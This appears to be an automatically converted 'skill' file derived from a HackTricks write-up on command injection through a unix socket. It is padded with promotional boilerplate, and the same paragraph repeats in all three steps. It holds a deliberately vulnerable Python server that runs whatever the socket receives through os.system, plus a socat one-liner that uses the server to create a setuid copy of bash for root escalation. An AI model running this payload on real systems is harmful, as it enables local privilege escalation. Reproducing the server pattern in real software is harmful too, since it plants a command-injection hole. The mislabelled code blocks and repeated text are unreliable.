---
id: challenge-socket-command-injection-28387a
name: socket command injection
description: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.
category: misc
triggers: [socket command injection, general, unknown, socket, command, injection]
tools: [socat, python]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-10e8086c9e75
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# socket command injection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-10e8086c9e75.json` (`TECH-6F0C6FAA9955B343`)
**Source validation:** `imported`

## When to use

- socket command injection
- general
- Unknown

## Steps

### 1. Socket binding example with Python

In the following example a unix socket is created (/tmp/socket_test.s) and everything received is going to be executed by os.system.I know that you aren't going to find this in the wild, but the goal of this example is to see how a code using unix sockets looks like, and how to manage the input in the worst case possible. {% code title="s.py" %} Execute the code using python: python s.py and check how the socket is listening: Exploit Learn AWS hacking from zero to hero with htARTE (HackTricks AW

```python
import socket
import os, os.path
import time
from collections import deque    

if os.path.exists("/tmp/socket_test.s"):
  os.remove("/tmp/socket_test.s")    

server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
server.bind("/tmp/socket_test.s")
os.system("chmod o+w /tmp/socket_test.s")
while True:
  server.listen(1)
  conn, addr = server.accept()
  datagram = conn.recv(1024)
  if datagram:
    print(datagram)
    os.system(datagram)
    conn.close()
```

### 2. Socket binding example with Python (command 2)

In the following example a unix socket is created (/tmp/socket_test.s) and everything received is going to be executed by os.system.I know that you aren't going to find this in the wild, but the goal of this example is to see how a code using unix sockets looks like, and how to manage the input in the worst case possible. {% code title="s.py" %} Execute the code using python: python s.py and check how the socket is listening: Exploit Learn AWS hacking from zero to hero with htARTE (HackTricks AW

```python
netstat -a -p --unix | grep "socket_test"
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
unix  2      [ ACC ]     STREAM     LISTENING     901181   132748/python        /tmp/socket_test.s
```

### 3. Socket binding example with Python (command 3)

In the following example a unix socket is created (/tmp/socket_test.s) and everything received is going to be executed by os.system.I know that you aren't going to find this in the wild, but the goal of this example is to see how a code using unix sockets looks like, and how to manage the input in the worst case possible. {% code title="s.py" %} Execute the code using python: python s.py and check how the socket is listening: Exploit Learn AWS hacking from zero to hero with htARTE (HackTricks AW

```python
echo "cp /bin/bash /tmp/bash; chmod +s /tmp/bash; chmod +x /tmp/bash;" | socat - UNIX-CLIENT:/tmp/socket_test.s
```

## Placeholders to review

`AF_UNIX`, `SOCK_STREAM`, `ACC`, `STREAM`, `LISTENING`, `UNIX`, `CLIENT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
